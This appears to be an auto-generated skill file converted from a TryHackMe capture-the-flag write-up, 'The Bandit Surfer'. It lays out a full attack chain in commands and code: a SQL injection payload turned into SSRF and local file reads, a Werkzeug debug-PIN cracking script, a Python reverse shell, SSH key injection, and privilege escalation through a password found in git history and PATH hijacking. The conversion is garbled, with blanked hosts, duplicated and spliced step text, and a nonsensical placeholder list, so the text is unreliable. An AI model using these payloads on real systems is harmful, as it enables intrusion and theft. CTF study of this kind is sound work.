---
id: challenge-the-bandit-surfer-cf0b43
name: The Bandit Surfer
description: Advent of Cyber '23 — Side Quest 4 (finale). A Flask application vulnerable to SQL injection that doubles as SSRF, leading to Werkzeug console RCE, then privilege escalation via git history and PATH hijacking on [. Objectives: Obtain user.txt as mcskidy Escalate to root and read root.txt + yetikey4.txt
category: web
triggers: [the bandit surfer, sql_injection, tryhackme, bandit, surfer]
tools: [nmap, curl, python, file, git]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: elyasuuuuu-write-up-e98c1d63de12
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# The Bandit Surfer

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-e98c1d63de12.json` (`TECH-90628D7A4E0EE4F6`)
**Source validation:** `imported`

## When to use

- The Bandit Surfer
- sql_injection
- TryHackMe

## Steps

### 1. Nmap

Primary service: port 8000 — Flask app serving three elf SVG images. Each image links to: Testing id=' triggers a 500 error with Flask debugger — Werkzeug debug mode is enabled. The /console endpoint exists but requires a PIN. The id parameter and debug console immediately suggest SQLi → SSRF → PIN crack → RCE.

```bash
nmap -sS -p-
```

### 2. Nmap (command 2)

Primary service: port 8000 — Flask app serving three elf SVG images. Each image links to: Testing id=' triggers a 500 error with Flask debugger — Werkzeug debug mode is enabled. The /console endpoint exists but requires a PIN. The id parameter and debug console immediately suggest SQLi → SSRF → PIN crack → RCE. Documented artifact: http://:8000/download?id=1

### 3. SQL injection discovery

The error reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

```python
query = "SELECT url FROM elves WHERE url_id = '%s'" % (file_id)
```

**Expected:** reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

### 4. SQL injection discovery (command 2)

The error reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

```bash
/download?id=1' AND 1=0 UNION ALL SELECT 'http://127.0.0.1:8000/test' WHERE ''='
```

**Expected:** reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

### 5. LFI via file://

Confirms: Flask user: mcskidy Flask path: /home/mcskidy/.local/lib/python3.8/site-packages/flask/app.py Files needed for PIN cracking:

```bash
/download?id=1' AND 1=0 UNION ALL SELECT 'file:///etc/passwd' WHERE ''='
/download?id=1' AND 1=0 UNION ALL SELECT 'file:///home/mcskidy/app/app.py' WHERE ''='
```

### 6. LFI via file:// (command 2)

Confirms: Flask user: mcskidy Flask path: /home/mcskidy/.local/lib/python3.8/site-packages/flask/app.py Files needed for PIN cracking:

```bash
file:///etc/machine-id
file:///sys/class/net/eth0/address
file:///proc/self/cgroup
```

### 7. Initial access — Werkzeug PIN crack

The Flask debug PIN is a SHA1 hash of public + private machine bits. Reference script (adapt MAC and machine-id to your instance): Open http://:8000/console, enter PIN.

```python
import hashlib
from itertools import chain

probably_public_bits = [
    "mcskidy",
    "flask.app",
    "Flask",
    "/home/mcskidy/.local/lib/python3.8/site-packages/flask/app.py",
]

private_bits = [
    str(0x024BAA220669),              # MAC eth0 decimal — YOUR VALUE
    b"",             # from /etc/machine-id
]

h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if isinstance(bit, str):
        bit = bit.encode("utf-8")
    h.update(bit)
h.update(b"cookiesalt")
h.update(b"pinsalt")
num = f"{int(h.hexdigest(), 16):09d}"[:9]
print("-".join(num[x:x+3] for x in range(0, 9, 3)))
```

### 8. Shell via console

Reverse shell in the Python debugger: Or inject your SSH public key into /home/mcskidy/.ssh/authorized_keys.

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("",9001))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
import pty; pty.spawn("sh")
```

### 9. Shell via console (command 2)

Reverse shell in the Python debugger: Or inject your SSH public key into /home/mcskidy/.ssh/authorized_keys.

```bash
ssh mcskidy@
cat ~/user.txt
```

### 10. mcskidy password from Git history

An older commit contains a MySQL password in app.py — reused as the system password for mcskidy. Output: /home/mcskidy first in secure_path enables PATH hijacking.

```bash
cd ~/app
git log
git show HEAD~2
```

**Expected:** Output: /home/mcskidy first in secure_path enables PATH hijacking.

### 11. mcskidy password from Git history (command 2)

An older commit contains a MySQL password in app.py — reused as the system password for mcskidy. Output: /home/mcskidy first in secure_path enables PATH hijacking.

```bash
sudo -l
# Enter recovered password
```

**Expected:** Output: /home/mcskidy first in secure_path enables PATH hijacking.

### 12. mcskidy password from Git history (command 3)

An older commit contains a MySQL password in app.py — reused as the system password for mcskidy. Output: /home/mcskidy first in secure_path enables PATH hijacking. Documented artifact: User mcskidy may run the following commands on proddb: (root) /usr/bin/bash /opt/check.sh secure_path=/home/mcskidy:/usr/local/sbin:...

**Expected:** Output: /home/mcskidy first in secure_path enables PATH hijacking.

## Placeholders to review

`SELECT`, `FROM`, `WHERE`, `AND`, `UNION`, `ALL`, `MAC`, `YOUR`, `VALUE`, `AF_INET`, `SOCK_STREAM`, `HEAD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
